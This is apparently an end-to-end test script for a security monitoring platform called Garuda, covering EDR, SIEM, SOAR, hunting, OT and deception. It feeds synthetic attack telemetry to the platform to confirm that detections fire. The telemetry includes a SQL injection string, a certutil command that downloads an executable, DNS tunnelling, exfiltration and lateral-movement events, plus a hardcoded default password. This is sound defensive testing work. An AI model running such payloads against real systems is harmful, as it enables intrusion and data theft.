import json
import os
import random
import sqlite3
import time
import urllib.error
import urllib.request

BASE = os.environ.get("GARUDA_BASE", "http://127.0.0.1:8080")
USER = os.environ.get("GARUDA_USER", "admin")
PASS = os.environ.get("GARUDA_PASS", "garuda-3n9iO0FlEx8i")
DATA_DIR = os.environ.get("GARUDA_DATA", "/tmp/opencode/garuda_public/data")
R = random.randint(1000, 9999)
ok = 0
fail = []
results = []


def call(method, path, token=None, body=None, headers=None):
    h = {"Content-Type": "application/json"}
    if token:
        h["Authorization"] = "Bearer " + token
    if headers:
        h.update(headers)
    data = json.dumps(body).encode() if body is not None else None
    last = None
    for attempt in range(5):
        req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
        try:
            with urllib.request.urlopen(req, timeout=25) as r:
                raw = r.read().decode()
                try:
                    return r.status, json.loads(raw or "{}")
                except ValueError:
                    return r.status, raw
        except urllib.error.HTTPError as e:
            raw = e.read().decode()
            if e.code in (502, 503, 504) and attempt < 4:
                time.sleep(2)
                last = (e.code, raw)
                continue
            try:
                return e.code, json.loads(raw or "{}")
            except ValueError:
                return e.code, raw
        except (urllib.error.URLError, TimeoutError, OSError) as e:
            last = e
            if attempt < 4:
                time.sleep(2)
                continue
            raise
    return last


def check(name, cond, detail=""):
    global ok
    results.append({"name": name, "ok": bool(cond), "detail": str(detail)[:300]})
    if cond:
        ok += 1
        print("PASS", name)
    else:
        fail.append(name)
        print("FAIL", name, detail)


t0 = time.time()
st, login = call("POST", "/api/login", body={"username": USER, "password": PASS})
tok = login.get("token") or login.get("access_token") if isinstance(login, dict) else None
check("login", st == 200 and bool(tok), (st, login))

for page in ("/edr", "/siem", "/soar", "/ops"):
    st, _ = call("GET", page + "?token=" + (tok or ""))
    check("page " + page, st == 200, st)

class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


_opener = urllib.request.build_opener(_NoRedirect)


def raw_get(url, opener=None, headers=None):
    o = opener or urllib.request.build_opener()
    for attempt in range(5):
        try:
            req = urllib.request.Request(url, headers=headers or {})
            with o.open(req, timeout=30) as r:
                return r.status, r.read()
        except urllib.error.HTTPError as e:
            return e.code, e.read()
        except (urllib.error.URLError, TimeoutError, OSError):
            if attempt == 4:
                raise
            time.sleep(2)


guard_status, _ = raw_get(BASE + "/edr", opener=_opener)
check("page guard (raw)", guard_status == 303, guard_status)

st, build = call("POST", "/api/edr/agents", tok, {
    "name": "e2e-agent-%d" % R, "os": "linux", "arch": "amd64",
    "interval": 5, "enable_response": True, "note": "e2e"})
check("build agent", st == 200 and build.get("id"), (st, build))
bid = build["id"]

dl_status, dl_bytes = raw_get(BASE + build["download"],
                              headers={"Authorization": "Bearer " + tok})
agent_src = dl_bytes.decode()
check("download agent", dl_status == 200 and "X-Agent-Key" in agent_src
      and "{{" not in agent_src, (dl_status, len(agent_src)))

con = sqlite3.connect(os.path.join(DATA_DIR, "garuda.db"))
con.row_factory = sqlite3.Row
key = con.execute("SELECT agent_key FROM edr_builds WHERE id=?", (bid,)).fetchone()["agent_key"]
con.close()

host = "e2e-box-%d" % R
st, reg = call("POST", "/api/edr/register", body={"info": {
    "host_id": host, "hostname": host, "os": "Linux 6.8", "kernel": "6.8",
    "arch": "x86_64", "ip": "10.9.9.9", "cpu": 2, "mem_mb": 2048,
    "packages": [{"name": "openssh-server", "version": "1:8.9p1-3ubuntu0.1"}]}},
    headers={"X-Agent-Key": key})
check("agent register", st == 200 and reg.get("endpoint_id"), (st, reg))
eid = reg["endpoint_id"]

st, before = call("GET", "/api/edr/state", tok)
n_det = len(before.get("detections") or [])

st, tel = call("POST", "/api/edr/telemetry", body={"info": {
    "host_id": host, "hostname": host, "os": "Linux 6.8",
    "packages": [{"name": "openssh-server", "version": "1:8.9p1-3ubuntu0.1"}]},
    "fim": [{"path": "/etc/hosts", "change": "modify", "old_sha256": "a" * 64,
             "new_sha256": "b" * 64, "host": host}],
    "rootkit": [{"indicator": "ld_preload", "path": "/etc/ld.so.preload",
                 "detail": "", "host": host}],
    "events": [], "files": []}, headers={"X-Agent-Key": key})
check("benign telemetry silent", st == 200 and tel.get("detections") == [], (st, tel))
check("vuln matched", any(v["cve"] == "CVE-2023-38408" for v in tel.get("vulns") or []),
      tel.get("vulns"))

ip = "45.155.%d.%d" % (R % 200, R % 250 + 1)
fails = [{"type": "auth", "action": "fail", "user": "root", "src_ip": ip,
          "service": "ssh", "ts": time.time()} for _ in range(9)]
st, tel2 = call("POST", "/api/edr/telemetry", body={
    "info": {"host_id": host, "hostname": host, "os": "Linux 6.8", "packages": []},
    "events": fails}, headers={"X-Agent-Key": key})
dets = [d for d in tel2.get("detections") or [] if d["rule_id"] == "AUTH-BRUTE-001"]
check("brute force detected", st == 200 and dets, (st, tel2.get("detections")))

time.sleep(1.5)
st, soar_state = call("GET", "/api/soar/state", tok)
runs = [r for r in soar_state.get("runs") or [] if r.get("detection_id") in
        {d.get("id") for d in dets}]
check("soar run executed", runs and runs[0]["status"] in ("done", "partial"),
      (runs[:1], soar_state.get("stats")))
check("incident opened", bool(soar_state.get("incidents")), soar_state.get("incidents")[:1])

st, act = call("POST", "/api/edr/actions", tok, {
    "endpoint_id": eid, "kind": "block_ip", "target": "198.51.100.77"})
check("action queued", st == 200 and act.get("id"), (st, act))
aid = act["id"]

st, poll1 = call("POST", "/api/edr/telemetry", body={
    "info": {"host_id": host, "hostname": host, "packages": []}}, headers={"X-Agent-Key": key})
check("unapproved action not dispatched",
      not any(a["id"] == aid for a in poll1.get("actions") or []), poll1.get("actions"))

st, _ = call("POST", "/api/edr/actions/%d/approve" % aid, tok)
check("action approved", st == 200, st)
st, poll2 = call("POST", "/api/edr/telemetry", body={
    "info": {"host_id": host, "hostname": host, "packages": []}}, headers={"X-Agent-Key": key})
sent = [a for a in poll2.get("actions") or [] if a["id"] == aid]
check("approved action dispatched", bool(sent), poll2.get("actions"))

st, _ = call("POST", "/api/edr/action-result", body={
    "action_id": aid, "result": {"ok": True, "rc": 0}}, headers={"X-Agent-Key": key})
check("action result accepted", st == 200, st)

st, src = call("POST", "/api/siem/sources", tok, {"name": "e2e-src-%d" % R, "kind": "firewall"})
check("source created", st == 200 and src.get("token"), (st, src))
st, ing = call("POST", "/api/siem/ingest", body={"events": [{
    "type": "http", "method": "GET", "path": "/e2e-%d" % R,
    "query": "id=1' UNION SELECT password FROM users--",
    "src_ip": "91.219.236.%d" % (R % 200 + 1), "ts": time.time()}]},
    headers={"X-Source-Token": src["token"]})
check("source sqli detected", st == 200 and any(
    d["rule_id"] == "WEB-SQLI-001" for d in ing.get("detections") or []), (st, ing))
st, bad = call("POST", "/api/siem/ingest", body={"events": []},
               headers={"X-Source-Token": "nope"})
check("source token rejected", st == 403, st)

st, gen = call("POST", "/api/soar/generate", tok,
               {"prompt": "respons malware dan rootkit", "create": False})
check("playbook generator", st == 200 and gen.get("generated", {}).get("steps"), (st, gen))

st, state = call("GET", "/api/edr/state", tok)
ep = [e for e in state.get("endpoints") or [] if e["id"] == eid]
check("endpoint online", ep and ep[0]["status"] == "online", ep[:1])
acts = [a for a in state.get("actions") or [] if a["id"] == aid]
check("action executed", acts and acts[0]["status"] == "executed", acts[:1])
check("fim recorded", any(f["path"] == "/etc/hosts" for f in state.get("fim") or []),
      len(state.get("fim") or []))


# ── FASE 0/1/2 additions ───────────────────────────────────────────────────
for page in ("/ops", "/hunting", "/secops"):
    st, _ = call("GET", page + "?token=" + (tok or ""))
    check("page " + page, st == 200, st)

qname = ("a" * 58) + ".evil-%d.example" % R
zeek = ("#separator \\x09\n"
        "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tquery\tqtype_name\trcode_name\tanswers\n"
        "%.3f\tC%d\t10.10.%d.%d\t5353\t8.8.8.8\t53\tudp\t%s\tTXT\tNOERROR\t-\n"
        % (time.time(), R, 40 + R % 100, 1 + R % 200, qname))
st, dns = call("POST", "/api/siem/ingest/net", tok,
               {"format": "zeek", "source": "zeek-e2e-%d" % R, "text": zeek})
check("dns c2 detected", st == 200 and any(
    d["rule_id"] == "NET-DNS-C2-001" for d in dns.get("detections") or []),
    (st, dns.get("detections")))

smb_evs = [{"type": "network", "dst_port": 445, "share": "ADMIN$",
            "src_ip": "10.11.%d.%d" % (R % 100, 1 + R % 200), "dst_ip": "10.10.30.%d" % (10 + i),
            "action": "success", "ts": time.time()} for i in range(3)]
st, smb = call("POST", "/api/siem/ingest", body={"events": smb_evs},
               headers={"X-Source-Token": src["token"]})
check("smb lateral detected", st == 200 and any(
    d["rule_id"] == "NET-LATERAL-001" for d in smb.get("detections") or []),
    (st, smb.get("detections")))

st, ld = call("POST", "/api/identity/lookup", tok, {"username": "svc-backup"})
check("ldap lookup degraded-clear", st in (200, 503) and (
    st == 200 or "LDAP" in str(ld) or "ldap" in str(ld)), (st, ld))
st, ldd = call("POST", "/api/identity/disable", tok, {"username": "svc-backup"})
check("ldap disable clear response", st in (200, 400, 503) and bool(ldd), (st, ldd))

st, kq = call("POST", "/api/edr/actions", tok,
              {"endpoint_id": eid, "kind": "kill_process", "target": "sleep"})
check("kill_process queued", st == 200 and kq.get("id"), (st, kq))
kid = kq["id"]
st, pollk = call("POST", "/api/edr/telemetry", body={
    "info": {"host_id": host, "hostname": host, "packages": []}},
    headers={"X-Agent-Key": key})
check("kill not dispatched unapproved", not any(
    a["id"] == kid for a in pollk.get("actions") or []), pollk.get("actions"))
call("POST", "/api/edr/actions/%d/approve" % kid, tok)
st, pollk2 = call("POST", "/api/edr/telemetry", body={
    "info": {"host_id": host, "hostname": host, "packages": []}},
    headers={"X-Agent-Key": key})
check("kill dispatched approved", any(
    a["id"] == kid for a in pollk2.get("actions") or []), pollk2.get("actions"))
call("POST", "/api/edr/action-result", body={"action_id": kid,
     "result": {"ok": True, "pids": [4242]}}, headers={"X-Agent-Key": key})

exfil_evs = [{"type": "network", "src_ip": "10.12.%d.%d" % (R % 100, 1 + R % 200), "dst_ip": "93.184.216.34",
              "domain": "drop-%d.example" % R, "dst_port": 443, "proto": "tcp",
              "bytes_out": 60 * 1024 * 1024, "bytes_in": 2 * 1024 * 1024,
              "ts": time.time()}]
st, exf = call("POST", "/api/siem/ingest", body={"events": exfil_evs},
               headers={"X-Source-Token": src["token"]})
check("exfil volume+ratio detected", st == 200 and any(
    d["rule_id"] == "NET-EXFIL-001" for d in exf.get("detections") or []),
    (st, exf.get("detections")))

st, sig = call("POST", "/api/sigma/reload", tok, {})
check("sigma community rules loaded", st == 200 and sig.get("count", 0) >= 6, (st, sig))
st, cert = call("POST", "/api/edr/telemetry", body={
    "info": {"host_id": host, "hostname": host, "packages": []},
    "events": [{"type": "process", "process": "C:\\Windows\\System32\\certutil.exe",
                "detail": "certutil -urlcache -f http://198.51.100.9/a.exe a.exe",
                "host": host, "ts": time.time()}]}, headers={"X-Agent-Key": key})
check("sigma certutil matched", st == 200 and any(
    d["rule_id"] == "SIGMA-certutil-download-yml" for d in cert.get("detections") or []),
    (st, cert.get("detections")))

tokq = "hunt-token-%d" % R
call("POST", "/api/siem/ingest", body={"events": [{
    "type": "process", "process": "x", "detail": tokq,
    "src_ip": "10.10.20.80", "ts": time.time()}]},
    headers={"X-Source-Token": src["token"]})
st, hs = call("POST", "/api/hunts", tok, {"name": "e2e-hunt-%d" % R,
             "query": tokq, "schedule_sec": 60, "threshold": 1})
check("hunt saved", st == 200 and hs.get("id"), (st, hs))
st, hr = call("POST", "/api/hunts/%d/run" % hs["id"], tok, {})
check("hunt alert fired", st == 200 and hr.get("count", 0) >= 1
      and hr.get("alerted"), (st, hr))
call("DELETE", "/api/hunts/%d" % hs["id"], tok)

st, inc = call("GET", "/api/soar/state", tok)
inc_id = (inc.get("incidents") or [{}])[0].get("id")
check("incident available", bool(inc_id), inc.get("incidents")[:1])
st, ob = call("POST", "/api/siem/incidents/%d/observables" % inc_id, tok,
              {"otype": "ip", "value": "203.0.113.%d" % (R % 200 + 1)})
check("case observable added", st == 200 and ob.get("id"), (st, ob))
st, obl = call("GET", "/api/siem/incidents/%d/observables" % inc_id, tok)
check("case observable listed", st == 200 and len(obl.get("observables") or []) >= 1, st)
st, ev = call("POST", "/api/siem/incidents/%d/evidence" % inc_id, tok,
              {"name": "e2e-note.txt", "content": "hello evidence"})
check("case evidence added", st == 200 and ev.get("sha256"), (st, ev))
evs = call("GET", "/api/siem/incidents/%d/evidence" % inc_id, tok)[1].get("evidence") or []
st, raw = raw_get(BASE + "/api/siem/evidence/%d/download" % evs[0]["id"],
                  headers={"Authorization": "Bearer " + tok})
check("case evidence download", st == 200 and raw == b"hello evidence", (st, raw[:40]))
st, tl = call("GET", "/api/siem/incidents/%d/timeline" % inc_id, tok)
check("case timeline merged", st == 200 and len(tl.get("timeline") or []) >= 2,
      len(tl.get("timeline") or []))

st, hh = call("GET", "/api/siem/sources/health", tok)
check("source health state", st == 200 and "counts" in hh, st)
st, dstate = call("GET", "/api/deception/state", tok)
check("deception tokens seeded", st == 200 and dstate.get("active", 0) >= 2, st)

st, oti = call("POST", "/api/ot/ingest", tok, {"format": "json", "events": [{
    "src_ip": "10.0.0.%d" % (R % 200 + 1), "dst_ip": "10.0.%d.250" % (R % 200 + 1),
    "dst_port": 502, "function_code": 16, "register": 40010,
    "authorized": False, "ot_protocol": "modbus", "ts": time.time()}]})
check("ot write detected", st == 200 and any(
    d["rule_id"] == "OT-ANOMALY-001" for d in oti.get("detections") or []),
    (st, oti))
st, otdev = call("GET", "/api/ot/devices", tok)
check("ot device inventory", st == 200 and len(otdev.get("devices") or []) >= 1, st)

st, ue = call("POST", "/api/ueba/recompute", tok, {})
check("ueba recompute", st == 200 and "users" in ue, (st, ue))

import base64 as _b64
st, art = call("POST", "/api/edr/artifacts", body={
    "host_id": host, "name": "e2e-b64.bin",
    "content_b64": _b64.b64encode(b"artifact-bytes").decode()},
    headers={"X-Agent-Key": key})
check("artifact b64 upload", st == 200 and art.get("sha256"), (st, art))
st, raw = raw_get(BASE + "/api/edr/artifacts/%d/download" % art["id"],
                  headers={"Authorization": "Bearer " + tok})
check("artifact b64 download", st == 200 and raw == b"artifact-bytes", (st, raw[:40]))

st, mq = call("POST", "/api/edr/actions", tok,
              {"endpoint_id": eid, "kind": "memory_dump", "target": "self"})
check("memory_dump queued", st == 200 and mq.get("id"), (st, mq))
call("POST", "/api/edr/actions/%d/approve" % mq["id"], tok)
st, pollm = call("POST", "/api/edr/telemetry", body={
    "info": {"host_id": host, "hostname": host, "packages": []}},
    headers={"X-Agent-Key": key})
check("memory_dump dispatched", any(
    a["id"] == mq["id"] for a in pollm.get("actions") or []), pollm.get("actions"))
call("POST", "/api/edr/action-result", body={"action_id": mq["id"],
     "result": {"ok": True, "bytes": 4096, "method": "proc_metadata"}},
     headers={"X-Agent-Key": key})

st, bad = call("POST", "/api/vuln/sync", tok, {"source": "bogus"})
check("vuln sync rejects unknown", st == 400, st)
st, vs = call("GET", "/api/vuln/state", tok)
check("vuln priority ranking", st == 200 and bool(vs.get("top"))
      and "priority" in (vs["top"][0] if vs.get("top") else {}), st)

report = {"generated": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
          "ok": not fail, "passed": ok, "failed": fail,
          "duration_sec": round(time.time() - t0, 1), "results": results}
open("e2e-report.json", "w").write(json.dumps(report, indent=2, ensure_ascii=False))
print("\n%d passed, %d failed (%.1fs)" % (ok, len(fail), time.time() - t0))
if fail:
    print("FAILED:", ", ".join(fail))
    raise SystemExit(1)
print("E2E PASS")
